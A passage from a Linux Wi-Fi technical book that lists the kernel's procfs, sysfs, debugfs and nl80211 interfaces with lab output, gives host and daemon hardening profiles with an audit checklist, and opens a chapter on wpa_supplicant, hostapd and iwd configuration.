`wlanN`, `monN`, the AP's BSS). cfg80211 and mac80211 project those objects into
the pseudo-filesystems, each with a different contract:

| Interface | Stability | Access | Holds |
|---|---|---|---|
| **procfs** | legacy | world-readable | `/proc/net/wireless` link stats; modules, netdev and crypto views; the `/proc/sys/net` tunables |
| **sysfs** | stable ABI | world-readable | per-object attributes of the wiphy, netdev and rfkill; module parameters; power management |
| **debugfs** | unstable, debug | root, opt-in | mac80211 internals: statistics, rate control, airtime, per-station counters, key *slots* |
| **nl80211** | the live API | `CAP_NET_ADMIN` | everything configurable at run time: power save, TX power, thresholds, channel, regulatory, MAC |

The single most important thing to know is that the **iwconfig-era `/proc`
knobs are gone**. In the Wireless Extensions days you set the RTS threshold,
fragmentation threshold, TX power, retry limits and power-save mode through
`/proc/net/wireless`-adjacent ioctls and a few `/proc` files. Those moved to
nl80211 (§12.5); the only `/proc` survivor of that era is the read-only
`/proc/net/wireless` statistics line. Readers who go looking for a writable
`/proc/sys/net/wireless/*` on a modern kernel will not find one — look to `iw`
instead.

## 12.2 procfs: the legacy and the survivors

### 12.2.1 /proc/net/wireless

The one genuinely Wi-Fi-specific procfs file. The kernel writes one line per
wireless interface; it is what `iwconfig` and `cat /proc/net/wireless` print.
From the lab (station `wlan1` associated to the lab AP):

````
Inter-| sta-|   Quality        |   Discarded packets               | Missed | WE
 face | tus | link level noise |  nwid  crypt   frag  retry   misc | beacon | 22
 wlan1: 0000   70.  -30.  -256        0      0      0      0      1        0
````

Field by field:

| Column | Meaning | Type / units | R/W | Lab value |
|---|---|---|---|---|
| `face` | interface name | string | R | `wlan1` |
| `status` | driver-private status word | hex | R | `0000` |
| Quality `link` | link quality | 0–70, unitless | R | `70` (synthetic) |
| Quality `level` | received signal level | dBm | R | `-30` (synthetic) |
| Quality `noise` | noise floor | dBm | R | `-256` (no estimate) |
| Discarded `nwid` | frames dropped, wrong network id | count | R | `0` |
| Discarded `crypt` | frames dropped, decryption failed | count | R | `0` |
| Discarded `frag` | frames dropped, reassembly failed | count | R | `0` |
| Discarded `retry` | frames dropped, too many retries | count | R | `0` |
| Discarded `misc` | other drops | count | R | `1` |
| Missed `beacon` | beacons the station missed | count | R | `0` |

A trailing `.` on a quality value means the driver flags it as updated. On
`mac80211_hwsim` the `link`, `level` and `noise` figures are fixed emulated
values — *signal quality is not reproducible on hwsim*; on real hardware they
track the RF link and are the cheapest way to watch a link degrade. The
`crypt` and `retry` counters are real and useful on any host: a climbing
`crypt` count on a WPA network is a sign of key mismatch or an injection attempt
(cross-ref the WIDS of Chapter 18).

### 12.2.2 Modules, netdevs, interrupts and crypto

Four general `/proc` files complete the Wi-Fi picture.

**`/proc/modules`** (the backing store `lsmod` reads) shows the stack loaded and
its dependency refcounts — the cleanest proof of what is live:

````
mac80211_hwsim 151552 0 - Live 0xffffffffc0749000
mac80211 1687552 1 mac80211_hwsim, Live 0xffffffffc0690000
libarc4 12288 1 mac80211, Live 0xffffffffc068f000
cfg80211 1515520 2 mac80211_hwsim,mac80211, Live 0xffffffffc0600000
````

The refcount column (`1`, `2`) is why you cannot `rmmod cfg80211` while a driver
is bound, and why the blacklist of §12.6.1 has to stop the driver loading in the
first place.

**`/proc/net/dev`** carries the byte/packet/error counters for every Wi-Fi
netdev — `wlan0`, `wlan1`, any `monN` — identical in format to a wired NIC; it
is the right place to read traffic volume without `CAP_NET_ADMIN`.

**`/proc/interrupts`** lists the IRQ line a real Wi-Fi driver registers
(`iwlwifi`, `ath10k`, `mt76` …); watching its rate is a quick health check on
hardware. `mac80211_hwsim` is a virtual driver and raises **no device
interrupt**, so there is no line to show — *not reproducible on hwsim*.

**`/proc/crypto`** enumerates the kernel crypto transforms the data path uses.
The 802.11 ciphers of Chapter 9 resolve to these templates: CCMP is
`ccm(aes)`, GCMP is `gcm(aes)`, the BIP management-frame protection of PMF uses
`cmac(aes)`/`gmac`. From the lab:

````
name         : ccm(aes)
driver       : ccm_base(ctr-aes-lib,cbcmac-aes-lib)
name         : gcm(aes)
driver       : gcm-aes-lib
name         : cmac(aes)
name         : rfc4106(gcm(aes))
````

The presence of a hardware-accelerated `driver` (e.g. `aesni_intel`,
`ccm-aes-ce`) rather than the generic `*-lib` shown here tells you whether AEAD
is offloaded to the CPU's AES instructions — a throughput, not a security,
concern. See Chapter 9 for how each cipher maps to WPA2/WPA3.

### 12.2.3 /proc/sys/net — the sysctl tree

The `/proc/sys/net` subtree is the file view of every `sysctl` knob. It is not
Wi-Fi-specific — there is no `net.wireless.*` — but it is where the host-level
network hardening of §12.6.3 is applied, and it matters *more* on a Wi-Fi host
than on a wired one because the medium is open to rogue APs and ARP/ND spoofing.
The relevant subtrees:

````
$ ls /proc/sys/net/
core   ipv4   ipv6   netfilter   unix   vsock
````

`net.ipv4.conf.<iface>.*` and `net.ipv6.conf.<iface>.*` exist per interface,
including one set per `wlanN`; the `all` and `default` pseudo-interfaces set the
value applied to every and to each newly created interface respectively. §12.6.3
is the full treatment; read it as the configuration counterpart of this section.

## 12.3 sysfs: the stable object tree

Where procfs is legacy, **sysfs is the stable ABI**: one directory per kernel
object, one file per attribute. This is what `udev`, NetworkManager and `iw`
read to discover devices.

### 12.3.1 /sys/class/ieee80211/phyN — the wiphy

Every radio is a directory under `/sys/class/ieee80211/`. The lab's `phy0`:

````
$ ls -l /sys/class/ieee80211/phy0/
-r--r--r-- address_mask
-r--r--r-- addresses
lrwxrwxrwx device -> ../../../hwsim0
-r--r--r-- index
-r--r--r-- macaddress
-r--r--r-- name
drwxr-xr-x power
drwxr-xr-x rfkill0
lrwxrwxrwx subsystem -> ../../../../../../class/ieee80211
-rw-r--r-- uevent
````

| Attribute | Meaning | Type | R/W | Lab value |
|---|---|---|---|---|
| `index` | the wiphy index (the `N` in `phyN`) | int | R | `0` |
| `name` | the phy name | string | R | `phy0` |
| `macaddress` | the radio's permanent MAC | MAC | R | `02:00:00:00:00:00` |
| `address_mask` | bits the driver may vary for virtual ifaces | MAC mask | R | `00:00:00:00:00:00` |
| `addresses` | every MAC this radio can hand to vifs | MAC list | R | `02:…:00 42:…:00 52:…:00` |
| `device` | symlink to the bus device behind the radio | symlink | R | `→ …/hwsim0` |
| `rfkillN/` | the radio's rfkill instance (§12.3.3) | dir | — | `rfkill0` |
| `power/` | device power-management attributes | dir | mixed | — |

The `device` symlink is the bridge from the abstract wiphy to the real bus
device: on hardware it points at a PCI/USB/SDIO node
(`…/0000:03:00.0`); on the lab it resolves to
`/sys/devices/virtual/mac80211_hwsim/hwsim0`, which is exactly how you tell a
virtual radio from a physical one in a script.

### 12.3.2 /sys/class/net/<iface> — the netdev

Each interface the radio exposes is an ordinary netdev under
`/sys/class/net/`, with one Wi-Fi-specific addition: the **`phy80211`**
symlink back to its wiphy. The lab's AP interface `wlan0`:

| Attribute | Meaning | Type | R/W | Lab value |
|---|---|---|---|---|
| `address` | current MAC (what MAC randomization changes) | MAC | R* | `02:00:00:00:00:00` |
| `type` | ARPHRD link type | int | R | `1` (Ethernet-framed) |
| `flags` | IFF_* interface flags | hex | R | `0x1003` (UP,BROADCAST,MULTICAST) |
| `operstate` | operational state | string | R | `up` |
| `mtu` | link MTU | int | R | `1500` |
| `phy80211` | symlink to the owning wiphy | symlink | R | `→ ../../ieee80211/phy0` |
| `wireless/` | legacy WEXT stats dir (if present) | dir | R | — |

`type` is worth a note: a managed/AP interface reports `1` (it hands the stack
Ethernet-framed packets); a **monitor** interface reports `803`
(`ARPHRD_IEEE80211_RADIOTAP`), which is how Chapter 17's capture tools recognise
a monitor vif. `address` is read-only through sysfs but set with
`ip link set <if> address …` (§12.6.2); the `*` marks it mutable by that path.

Beneath the netdev, `device/power/` exposes **runtime power management** for the
underlying bus device:

````
$ cat /sys/class/net/wlan0/device/power/control
auto
$ cat /sys/class/net/wlan0/device/power/runtime_status
unsupported
````

`control=auto` lets the bus autosuspend the idle device; `on` pins it awake.
On hwsim `runtime_status` is `unsupported` (a virtual device has no real power
states) — *actual PM states are not reproducible on hwsim*. On a laptop this is
where you confirm the Wi-Fi card is allowed to runtime-suspend; note this is bus
power management, distinct from 802.11 **power save** (§12.5), which is a MAC
behaviour set over nl80211.

### 12.3.3 /sys/class/rfkill — the kill switches

`rfkill` is the kernel's radio on/off framework. Each wiphy gets an instance
under both `/sys/class/ieee80211/phyN/rfkillM/` and the flat
`/sys/class/rfkill/rfkillM/`. From the lab (three radios):

````
== /sys/class/rfkill/rfkill0
  name   phy0
  type   wlan
  soft   0
  hard   0
````

| Attribute | Meaning | Type | R/W | Lab value |
|---|---|---|---|---|
| `name` | the owning object | string | R | `phy0` |
| `type` | radio class | enum | R | `wlan` |
| `soft` | software block (set by rfkill / `nmcli`) | 0/1 | **R/W** | `0` |
| `hard` | hardware block (a physical switch/BIOS) | 0/1 | R | `0` |
| `state` | combined legacy state | enum | R/W | — |

`soft` is the one you write — directly, or via `rfkill block wlan`. `hard`
reflects a physical switch and is **read-only by design**: software must not be
able to defeat a hardware kill. Blocking at boot (§12.6.1) is the cleanest way
to ship a device with its radio off until policy enables it. The lab run blocks
and unblocks all three radios and reads the state back to confirm:

````
$ rfkill block wlan
$ rfkill list wifi          # -> all three: Soft blocked: yes
$ rfkill unblock wlan       # -> all three: Soft blocked: no
````

### 12.3.4 Module parameters and power management

`/sys/module/<name>/parameters/` exposes each module's load-time parameters as
live files (most read-only after load). The three that matter are the hwsim
test driver and the two stack cores:

````
== mac80211_hwsim
  radios               3
  channels             1
  mlo                  N
  multi_radio          N
  support_p2p_device   Y
  regtest              0
== cfg80211
  bss_entries_limit    1000
  cfg80211_disable_40mhz_24ghz N
  ieee80211_regdom     00
== mac80211
  beacon_loss_count    7
  ieee80211_default_rc_algo minstrel_ht
  max_probe_tries      5
  probe_wait_ms        500
````

The security-relevant one is **`cfg80211/parameters/ieee80211_regdom`**: it is
the regulatory domain the kernel applies at module load, shown here as `00`
(world). Set it from the module line (§12.6.1) so 6 GHz and DFS rules apply
before the first scan. `mac80211_hwsim/parameters/radios` confirms the lab's
three virtual radios; on a real host these parameters are how you read what a
driver was loaded with (e.g. `iwlwifi/parameters/power_save`,
`11n_disable`).

## 12.4 debugfs: the mac80211 tree

mac80211 mirrors its internal state under
`/sys/kernel/debug/ieee80211/phyN/`. This tree is **unstable** (names change
between kernels), **root-only**, and present only when the kernel is built with
`CONFIG_MAC80211_DEBUGFS` and debugfs is mounted
(`mount -t debugfs none /sys/kernel/debug`). It is the richest view of the
stack. This section **enumerates** the entries; using them to chase a live bug —
and the tracepoints that go with them — is Chapter 20's subject.

### 12.4.1 The per-wiphy tree

````
$ ls /sys/kernel/debug/ieee80211/phy0
airtime_flags  aql_enable  aql_pending  aql_threshold  aql_txq_limit  aqm
force_tx_status  fragmentation_threshold  ht40allow_map  hw_conf  hwflags
hwsim  keys  long_retry_limit  misc  power  queues  rate_ctrl_alg  rc
reset  rts_threshold  short_retry_limit  statistics  total_ps_buffered
user_power  wep_iv
````

| Entry | Meaning | Type | R/W | Lab value |
|---|---|---|---|---|
| `hwflags` | driver/hardware capability flags | flag list | R | see below |
| `rts_threshold` | RTS/CTS threshold | bytes, `-1`=off | R here | `-1` |
| `fragmentation_threshold` | fragmentation threshold | bytes, `-1`=off | R here | `-1` |
| `long_retry_limit` | retries for frames above RTS size | count | R | `4` |
| `short_retry_limit` | retries for frames below RTS size | count | R | `7` |
| `aqm` | per-queue airtime/fq_codel counters | table | R/W subset | fq_flows_cnt 4096 |
| `aql_enable` / `aql_threshold` | Airtime Queue Limits | bool / µs | R/W | `1` / `24000` |
| `rc` / `rate_ctrl_alg` | rate-control (minstrel) state | dir/string | R | — |
| `statistics` | aggregate RX/TX/drop counters | dir | R | — |
| `keys` | installed group-key *slots* (never material) | dir | R | — |
| `wep_iv` | WEP IV counter (legacy) | int | R | — |

The thresholds are readable here but are **set over nl80211** (§12.5), not by
writing these files — these are the debug mirror. `hwflags` is the capability
bitmap the driver advertises to mac80211; the lab's software radio reports a
generous set:

````
SIGNAL_DBM  AMPDU_AGGREGATION  SUPPORTS_PS  MFP_CAPABLE  WANT_MONITOR_VIF
SUPPORT_FAST_XMIT  REPORTS_TX_ACK_STATUS  SUPPORTS_MULTI_BSSID  ...
````

`MFP_CAPABLE` (management-frame protection, i.e. PMF) and `AMPDU_AGGREGATION`
are the two to check on real hardware — the first gates WPA3/PMF, the second
aggregation throughput.

### 12.4.2 Per-interface and per-station

Each netdev gets a `netdev:<iface>/` subdir; on an AP it holds the BSS
parameters and, crucially, a **`stations/`** directory with one entry per
associated station — created the moment a station associates:

````
$ ls /sys/kernel/debug/ieee80211/phy0/netdev:wlan0/
ap_power_level  default_multicast_key  dtim_count  flags  hw_queues  state
stations  txpower  tkip_mic_test  rc_rateidx_mask_2ghz  ...
$ ls -d .../netdev:wlan0/stations/*/
.../stations/02:00:00:00:01:00/
````

The per-station directory (the lab station `02:00:00:00:01:00`) carries the
live link state for that peer:

````
agg_status  aid  airtime  aqm  flags  ht_capa  vht_capa  he_capa  eht_capa
last_seq_ctrl  num_ps_buf_frames  rc_stats  rc_stats_csv  rx_duplicates
rx_fragments  tx_filtered
````

| Entry | Meaning | Type |
|---|---|---|
| `aid` | association id | int |
| `airtime` | airtime used/weight (fairness) | table |
| `rc_stats` | per-rate success/attempt (minstrel) | table |
| `{ht,vht,he,eht}_capa` | the peer's negotiated capabilities | decoded |
| `rx_fragments` / `rx_duplicates` | reassembly and dup counters | counts |
| `agg_status` | per-TID block-ack aggregation state | table |

Note what is **not** here: a station `keys` sub-directory lists key *slots* by
index when present, and never exposes key material — the lab station's slot
list was empty at capture time because the pairwise key is installed at the
netdev level. debugfs is safe to read on a running AP for exactly this reason.

### 12.4.3 hwsim, cfg80211 and dynamic_debug

Two more trees round out the enumeration:

- **`/sys/kernel/debug/ieee80211/phyN/hwsim`** — the hwsim per-radio node,
  present only for the test driver; a real driver exposes its own node here
  (`iwlwifi/`, `ath11k/`). (A top-level `/sys/kernel/debug/mac80211_hwsim/`
  node is *not* created by this driver build — the per-phy `hwsim` file is the
  hwsim control surface.)
- **`/sys/kernel/debug/dynamic_debug/control`** — the kernel-wide table of
  `pr_debug()` call sites. It is not under the ieee80211 tree, but it is how you
  turn on verbose cfg80211/mac80211 logging without rebuilding. The lab kernel
  has 102 matching sites:

````
$ grep -cE "cfg80211|mac80211" /sys/kernel/debug/dynamic_debug/control
102
$ grep mac80211 .../dynamic_debug/control | head -1
net/mac80211/mlme.c:3723 [mac80211]ieee80211_handle_pwr_constr =p "..."
````

Enabling a site (`echo 'module mac80211 +p' > .../control`) is a Chapter 20
technique; here it is listed so you know the surface exists and that it is a
privileged, debug-only control.

## 12.5 The nl80211 surface that replaced the old /proc knobs

The knobs an administrator actually turns at run time are **not** files any
more — they are nl80211 commands, and `iw` is the reference front end (the old
WEXT ioctls behind `iwconfig` are deprecated; Chapter 10). Point your scripts
and your muscle memory here, not at `/proc`:

| Knob | Old location | Now (nl80211 / `iw`) | Lab result |
|---|---|---|---|
| Power save | WEXT ioctl | `iw dev wlan0 set power_save on\|off` | `off` set and read back |
| TX power | WEXT / `/proc` | `iw dev wlan0 set txpower …`; read via `iw dev … info` | `txpower 20.00 dBm` |
| RTS threshold | WEXT | `iw phy phy0 set rts <bytes\|off>` | set `2347`, mirror confirms |
| Frag threshold | WEXT | `iw phy phy0 set frag <bytes\|off>` | set `2346`, mirror confirms |
| Retry limits | WEXT | `iw phy phy0 set retry short N long M` | — |
| Channel/width | WEXT | `iw dev wlan0 set channel`/`freq` | AP on ch 6 (2437 MHz) |
| Regulatory | `crda` | `iw reg set <CC>` / `iw reg get` | see §12.6.1 |
| MAC address | `ifconfig hw` | `ip link set <if> address …` + daemon randomization | changed, §12.6.2 |

The lab setting and reading back a couple of them:

````
$ iw dev wlan1 set power_save off
$ iw dev wlan1 get power_save
Power save: off
$ iw phy phy0 set rts 2347
$ cat /sys/kernel/debug/ieee80211/phy0/rts_threshold
2347
$ iw dev wlan0 info | grep -i txpower
	txpower 20.00 dBm
````

`txpower` reads `20.00 dBm` on hwsim, but *real per-channel TX-power limits are
not reproducible on a software radio* — on hardware the value is clamped by the
regulatory domain and the driver. **Who sets these in practice?**
NetworkManager sets power save per connection (`wifi.powersave`: `2`=enable,
`3`=don't-touch) and the MAC via `wifi.cloned-mac-address`; `wpa_supplicant`
sets power save through the driver and the MAC via `mac_addr`; `iwd` through its
`[General]` settings. You rarely type `iw set` on a managed host — you configure
the daemon (§12.6.4, Chapter 13) and it issues the nl80211 command.

## 12.6 Secure and optimal configuration

Harden in order of impact: remove what you do not run, randomize what identifies
you, lock down the host network stack, then tighten the daemons. The concrete
artifacts — four `sysctl.d` profiles, a `modprobe.d` fragment, a systemd
drop-in, and two audit scripts — live in `examples/config/` and are embedded
below; each was applied and verified in the lab (`results/config-*.txt`).

### 12.6.1 Module and driver hardening

**Remove what is unused.** On a wired-only host, blacklist the driver and the
`cfg80211`/`mac80211` core so the hostile-frame parsers never load at all:

````{.ini .listing}
# /etc/modprobe.d/wifi-off.conf
install iwlwifi  /bin/false
install mac80211 /bin/false
install cfg80211 /bin/false
blacklist iwlwifi
````

Or soft-disable at runtime: `rfkill block wifi`, and `nmcli radio wifi off`. On
a host that *does* use Wi-Fi, blacklist only the drivers you do not ship, stop
the `mac80211_hwsim` test driver from ever autoloading, and pin the regulatory
domain at module load:

<!-- include-code: ini ../examples/config/modprobe.d/wifi-harden.conf -->

**Set the correct regulatory domain** (`iw reg set <CC>`): it is a safety and a
6 GHz/DFS-correctness control, not a place to seek extra channels. Prefer the
distro's `/etc/conf.d/wireless-regdom` or the `cfg80211.ieee80211_regdom=`
module parameter so it is set before the first scan.

**Keep the regulatory database signed.** The lab kernel is built with
`CONFIG_CFG80211_REQUIRE_SIGNED_REGDB` — you can watch it load its compiled-in
X.509 certificate at boot — so only a signed `regulatory.db` is accepted and a
permissive one cannot be swapped in. With the database loaded, `iw reg set`
applies the domain:

````
$ iw reg set FR
$ iw reg get | grep -m1 country
country FR: DFS-ETSI
````

The domain now carries the ETSI DFS rules for France. (On some lab-VM boots the
`regulatory.db` firmware load *races* and is rejected —
`loaded regulatory.db is malformed or signature is missing/invalid` — and the
domain then stays world `00`; that is a VM firmware-timing artifact, not a
real-host behaviour and not the kernel rejecting Debian's signed db. *Actual
per-channel TX-power enforcement is not reproducible on a software radio*
regardless of the domain.)

**Lock down module loading and firmware.** Enable module signature enforcement
(`CONFIG_MODULE_SIG_FORCE`) and kernel **lockdown**, use Secure Boot, and keep
`linux-firmware` current — many Wi-Fi fixes ship as firmware, which is a trust
anchor (Chapter 10, §10.4). Restrict who can put an interface into **monitor
mode** or create interfaces: these need `CAP_NET_ADMIN`; do not hand it out
broadly. **Trim build options** on a custom kernel: drop drivers you do not
ship and modes you do not use, and keep `CONFIG_CFG80211_REQUIRE_SIGNED_REGDB`
on.

**Disable WEXT.** The deprecated Wireless Extensions compatibility layer
(`CONFIG_CFG80211_WEXT`) exists only for `iwconfig`-era tools; on a modern,
nl80211-only user space it is dead weight and extra surface. Drop it from a
custom kernel, or neutralize the legacy tools.

### 12.6.2 MAC-address randomization

Randomize MAC addresses to resist cross-network tracking (the probe-request and
association address is otherwise a durable identifier on the open medium).
NetworkManager: `wifi.scan-rand-mac-address=yes` and
`wifi.cloned-mac-address=random` (or `stable` for a per-network stable random
address); iwd: `[General] AddressRandomization=network`; wpa_supplicant:
`mac_addr=1`, `preassoc_mac_addr=1`. The kernel mechanism underneath all three
is a write to the netdev address, which the lab verifies directly:

````
$ cat /sys/class/net/wlan2/address
02:00:00:00:02:00
$ ip link set wlan2 down
$ ip link set wlan2 address 02:00:de:ad:be:ef
$ cat /sys/class/net/wlan2/address
02:00:de:ad:be:ef
````

Set the locally-administered bit (the `02` here) and clear the multicast bit; the
daemon settings above do this per connection so you never type it by hand.

### 12.6.3 sysctl: hardening the network stack of a Wi-Fi host

The `/proc/sys/net` knobs of §12.2.3 are host hardening, but they matter more on
Wi-Fi: the medium is open, a rogue AP can forge ICMP/ND redirects and router
advertisements, and ARP/ND spoofing between associated stations is trivial. Four
profiles cover the common roles; install one as `/etc/sysctl.d/90-wifi-*.conf`
and apply with `sysctl --system`. Each was applied with `sysctl -p` in the lab
and the result read back with `sysctl -a | grep` (`results/config-sysctl.txt`).

**Which are Wi-Fi-specific vs general host hardening?** None of the keys is
literally under `net.wireless`, but their *weight* differs by medium. The
redirect, source-route, ARP and IPv6-RA controls are the ones that defend
specifically against the rogue-AP / spoofing threats of the open medium;
`rp_filter`, `tcp_syncookies`, `bpf_jit_harden` and the ICMP-broadcast controls
are general host hardening that you want everywhere and simply must not forget on
a roaming client.

**Profile 1 — laptop / client.** Not a router; strict anti-spoofing; reject
every redirect and source route; IPv6 privacy addresses; accept RA (a SLAAC
client needs it) but take only the default route from it.

<!-- include-code: ini ../examples/config/sysctl.d/90-wifi-client.conf -->

**Profile 2 — home AP (routed / NAT).** Forwarding is *on* — the opposite of the
client — so the rest of the file makes that safe: loose reverse-path filtering
for asymmetric routing, no redirects in or out, no RA accepted on the forwarding
interfaces (the AP itself emits RAs to its clients).

<!-- include-code: ini ../examples/config/sysctl.d/90-wifi-home-ap.conf -->

**Profile 3 — enterprise / gateway AP (often bridged).** Builds on the home
profile for many stations: it adds the **bridge-netfilter** knobs so bridged
station traffic still traverses `ip/ip6tables/arptables` (requires
`modprobe br_netfilter`) and sizes connection tracking. In the lab,
`br_netfilter` is not built into the kernel, so those three keys report
`cannot stat …` — *the bridged-AP path is not reproducible on this lab kernel*;
the file is valid and applies on a real bridged AP host.

<!-- include-code: ini ../examples/config/sysctl.d/90-wifi-gateway-ap.conf -->

**Profile 4 — hardened / kiosk.** The most restrictive: a single-purpose device
on one known network. All redirects off, aggressive ARP hardening including
dropping gratuitous ARP, and — *only when justified* because the device is truly
IPv4-only — IPv6 disabled entirely, which removes the whole ND/RA/SLAAC attack
surface.

<!-- include-code: ini ../examples/config/sysctl.d/90-wifi-hardened.conf -->

Applying the client profile in the lab set every knob as expected (one key,
`accept_ra_rtr_pref`, is absent from the minimal lab kernel and reports
`cannot stat` — it exists on a stock kernel):

````
$ sysctl -p 90-wifi-client.conf      # excerpt of the read-back
net.ipv4.conf.all.rp_filter = 1
net.ipv4.conf.all.accept_redirects = 0
net.ipv4.conf.all.arp_ignore = 1
net.ipv4.conf.all.arp_announce = 2
net.core.bpf_jit_harden = 2
````

### 12.6.4 Daemon and service hardening

**Require modern security on anything you run.** For a client, prefer WPA3 and
set `pmf=2` (PMF required) where supported; offer WPA2 only as `WPA-PSK SAE`
with `ieee80211w=1` where you must interoperate. For an access point, harden
**hostapd**: `wpa=2` (or WPA3 `sae`), `ieee80211w=2` (PMF required),
`wps_state=0` (WPS off), `rsn_pairwise=CCMP` (GCMP on Wi-Fi 6/7; never TKIP or
WEP), a long random passphrase or 802.1X, `disassoc_low_ack=1`, management-frame
rate limiting, SAE hash-to-element (`sae_pwe=2`/`sae_password`), and
`ignore_broadcast_ssid` only as defense-in-depth (it is not real secrecy). **PMF
is what neutralizes the deauthentication attacks of Chapter 18.** The config
detail for all of these is Chapter 13; this section owns only the posture and
the service sandbox.

**Sandbox the service.** `hostapd` and `wpa_supplicant` run as root but need
only two capabilities — `CAP_NET_ADMIN` (configure the radio) and `CAP_NET_RAW`
(send/receive raw management frames). A systemd drop-in drops everything else
and seals the filesystem and system-call surface:

<!-- include-code: ini ../examples/config/systemd/hostapd-hardening.conf -->

Install it as `/etc/systemd/system/hostapd.service.d/hardening.conf` (the same
template, with the unit renamed, hardens `wpa_supplicant@.service` and `iwd`),
then `systemctl daemon-reload && systemctl restart hostapd`. The two capability
lines and `NoNewPrivileges=yes` are the core; `ProtectSystem=strict`,
`PrivateTmp=yes` and the `SystemCallFilter` lines shrink what a compromised
daemon can reach.

## 12.7 The hardening checklist and audit

The checklist below ties each setting to the profile that needs it, the reason,
and how to verify. "C/H/A" = client / home-AP (and gateway) / all.

| Setting | Profile | Why it matters (more on Wi-Fi) | Verify |
|---|---|---|---|
| `ip_forward=0` | C | a client is not a router | `sysctl net.ipv4.ip_forward` |
| `ip_forward=1` + firewall | H | AP routes stations to the WAN | `sysctl net.ipv4.ip_forward` |
| `rp_filter` 1 (C) / 2 (H) | A | drop spoofed source addresses | `sysctl …conf.all.rp_filter` |
| `accept_redirects=0` (v4+v6) | A | rogue AP forges ICMP/ND redirects | `sysctl …accept_redirects` |
| `send_redirects=0` | A | do not leak topology / aid MITM | `sysctl …send_redirects` |
| `accept_source_route=0` | A | no attacker-chosen path | `sysctl …accept_source_route` |
| `arp_ignore=1`, `arp_announce=2` | A | limit ARP-spoof surface between STAs | `sysctl …arp_ignore` |
| `icmp_echo_ignore_broadcasts=1` | A | ignore smurf amplification | `sysctl …ignore_broadcasts` |
| `tcp_syncookies=1` | A | SYN-flood resistance | `sysctl …tcp_syncookies` |
| `bpf_jit_harden=2` | A | eBPF JIT constant blinding | `sysctl net.core.bpf_jit_harden` |
| IPv6 `use_tempaddr=2` | C | privacy addresses resist tracking | `sysctl …use_tempaddr` |
| IPv6 `disable_ipv6=1` | kiosk | remove ND/RA surface (IPv4-only only) | `sysctl …disable_ipv6` |
| `bridge-nf-call-*=1` | H (bridged) | filter bridged station traffic | `sysctl net.bridge.…` |
| blacklist unused drivers | A | shrink hostile-frame parsers | `lsmod`; §12.6.1 |
| `mac80211_hwsim` not autoloaded | A | test driver off a real host | `grep modprobe.d` |
| regulatory domain set | A | 6 GHz/DFS correctness + legality | `iw reg get` |
| signed regdb required | A | permissive regdb cannot be swapped | kernel config / `dmesg` |
| MAC randomization on | C | resist cross-network tracking | `ip link`; daemon config |
| rfkill at boot (if policy) | A | ship with radio off until enabled | `rfkill list` |
| `ieee80211w=2` (AP) / `pmf=2` (STA) | A | neutralize deauth (Chapter 18) | daemon config |
| `wps_state=0`, no TKIP/WEP | H | remove known-broken auth/crypto | `hostapd.conf` |
| systemd sandbox on daemons | A | contain a compromised daemon | `systemctl show hostapd` |

Two scripts in `examples/config/` automate this. **`wifi-sysfs-audit.sh`** is a
read-only enumerator — it walks procfs/sysfs/debugfs for every wiphy and Wi-Fi
netdev and prints path = value, exactly the inventory of §12.2–§12.4, safe to
run on any host:

<!-- include-code: bash ../examples/config/wifi-sysfs-audit.sh -->

**`wifi-harden-audit.sh`** checks the running system against the checklist and
prints `PASS`/`WARN` with the reason, taking the profile as an argument; its exit
status is the number of warnings:

<!-- include-code: bash ../examples/config/wifi-harden-audit.sh -->

Run in the lab against the applied client profile it reports thirteen passes and
one expected warning — the one gap is that the `mac80211_hwsim` *test* driver is
(correctly, for the lab) present rather than blacklisted:

````
== Wi-Fi hardening audit (profile: client) ==
PASS net.ipv4.ip_forward                 = 0   - a client is not a router
PASS net.ipv4.conf.all.rp_filter         = 1   - strict reverse-path filtering
PASS net.ipv4.conf.all.accept_redirects  = 0   - reject rogue-AP ICMP redirects
PASS net.core.bpf_jit_harden             = 2   - eBPF JIT constant blinding
WARN mac80211_hwsim not blacklisted (test driver)
PASS regulatory domain = FR
== summary: 13 pass, 1 warn ==
````

On a real, hardened host the remaining warning clears too (the Wi-Fi driver you
do not use is blacklisted and the test driver never ships). The capture scripts
themselves — `run.sh` plus the four `sysctl.d` profiles, the `modprobe.d`
fragment, the systemd drop-in and these two audit scripts — are the reference
implementation of this chapter; run them with `make lab EX=config` and read the
result in `results/config-*.txt`.


# 13. User Space: Supplicant, hostapd, NetworkManager, iwd

The daemons of this chapter are where Wi-Fi *authentication* is actually
implemented on Linux. §13.1 is the component map; §13.2–§13.11 are a complete,
honest catalog of the authentication methods those daemons speak — personal and
enterprise, link-layer and backend — and §13.12 demonstrates the main ones on
the virtual-radio lab. Cross-references: Chapter 9 owns the **cryptography** of
each method (ciphers, the PMK/PTK hierarchy, SAE/OWE maths, KDFs); Chapter 18
owns the **attacks and CVEs** (KRACK, Dragonblood, PMKID, EAP credential theft,
BlastRADIUS); Chapter 7 owns the **scan/auth/assoc sequence** and Chapter 8 the
**frame and EAPOL layout**. This chapter owns the **authentication
architecture** and points at those where the detail lives.

## 13.1 The user-space components

| Component | Role | Config |
|---|---|---|
| **wpa_supplicant** | station authentication, 4-way handshake, SAE, EAP, roaming | `/etc/wpa_supplicant/wpa_supplicant.conf`; `wpa_cli` |
| **iwd** | leaner alternative supplicant (Intel), own netlink use, built-in DHCP | `/etc/iwd/`, `/var/lib/iwd/*.psk`; `iwctl` |
| **hostapd** | turn a radio into an access point / authenticator | `/etc/hostapd/hostapd.conf`; `hostapd_cli` |
| **NetworkManager** | high-level connection manager; uses wpa_supplicant or iwd | `nmcli`, `nmtui`, `/etc/NetworkManager/` |
| **systemd-networkd + wpa_supplicant** | headless/server networking | `.network` units |

A minimal `wpa_supplicant.conf` for WPA2/WPA3 personal:

```ini
ctrl_interface=/run/wpa_supplicant
update_config=1
pmf=1                       # 1=enable where available, 2=require (WPA3)
network={
    ssid="MyNetwork"
    key_mgmt=WPA-PSK SAE    # offer both WPA2-PSK and WPA3-SAE
    psk="correct horse battery staple"
    ieee80211w=1
}
```

A minimal `hostapd.conf` for a WPA2/WPA3 5 GHz AP (see §12 for hardening):

```ini
interface=wlan0
driver=nl80211
ssid=MyAP
hw_mode=a
channel=36
ieee80211n=1
ieee80211ac=1
wpa=2
wpa_key_mgmt=WPA-PSK SAE
rsn_pairwise=CCMP
ieee80211w=2
wpa_passphrase=correct horse battery staple
wps_state=0
```

The rest of the chapter expands the `key_mgmt` / `wpa_key_mgmt` line: every value
it can take is a different authentication method.

## 13.2 Where authentication happens: link layer, RSN, backend

![Figure 13.1: link-layer auth vs the RSN handshake vs the AAA backend](diagrams/ch13-auth-layers.svg)

